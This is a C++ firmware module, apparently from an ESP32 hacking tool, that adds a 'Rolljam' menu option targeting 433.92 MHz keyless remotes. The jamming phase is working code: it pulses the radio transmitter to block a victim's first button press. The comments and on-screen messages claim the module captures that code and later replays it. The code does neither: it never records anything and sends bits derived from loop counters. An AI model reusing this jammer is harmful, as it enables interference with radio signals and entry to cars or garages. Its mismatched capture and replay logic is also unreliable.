#include "rf_rolljam.h"
#include "rf_utils.h"
#include "core/display.h"
#include <globals.h>

static float rj_freq = 433.92;

// Rolljam attack — jam first transmission, capture second, replay first
void rf_rolljam() {
    while (true) {
        options = {
            {"Start", []() { returnToMenu = false; }},
            {"Frequency: " + String(rj_freq, 2) + " MHz", []() {}},
            {"Back", []() { returnToMenu = true; }},
        };
        loopOptions(options);

        if (returnToMenu) return;

        int txpin;
        if (bruceConfigPins.rfModule == CC1101_SPI_MODULE) {
            txpin = bruceConfigPins.CC1101_bus.io0;
            if (!initRfModule("tx", rj_freq)) return;
        } else {
            txpin = bruceConfigPins.rfTx;
            if (!initRfModule("tx")) return;
        }

        pinMode(txpin, OUTPUT);
        setMHZ(rj_freq);

        // Phase 1: Jam the first transmission window
        displayRedStripe("Rolljam: Jamming...",
            getComplementaryColor2(bruceConfig.priColor),
            bruceConfig.priColor);
        for (int i = 0; i < 200 && !check(EscPress); i++) {
            digitalWrite(txpin, HIGH); delayMicroseconds(500);
            digitalWrite(txpin, LOW);  delayMicroseconds(500);
        }

        // Phase 2: Wait/capture window for the user's retransmission
        displayRedStripe("Rolljam: Waiting for retransmit...",
            getComplementaryColor2(bruceConfig.priColor),
            bruceConfig.priColor);
        delay(3000); // Give user time to press the button again

        // Phase 3: Replay the jammed first code
        displayRedStripe("Rolljam: Replaying captured code...",
            getComplementaryColor2(bruceConfig.priColor),
            bruceConfig.priColor);
        for (int rep = 0; rep < 5 && !check(EscPress); rep++) {
            digitalWrite(txpin, HIGH); delayMicroseconds(400);
            digitalWrite(txpin, LOW);  delayMicroseconds(400);
            for (int bit = 15; bit >= 0; bit--) {
                bool b = (rep << 4 | (bit & 0xF)) & 1;
                digitalWrite(txpin, HIGH);
                delayMicroseconds(b ? 800 : 400);
                digitalWrite(txpin, LOW);
                delayMicroseconds(b ? 400 : 800);
            }
        }

        digitalWrite(txpin, LOW);
        deinitRfModule();
    }
}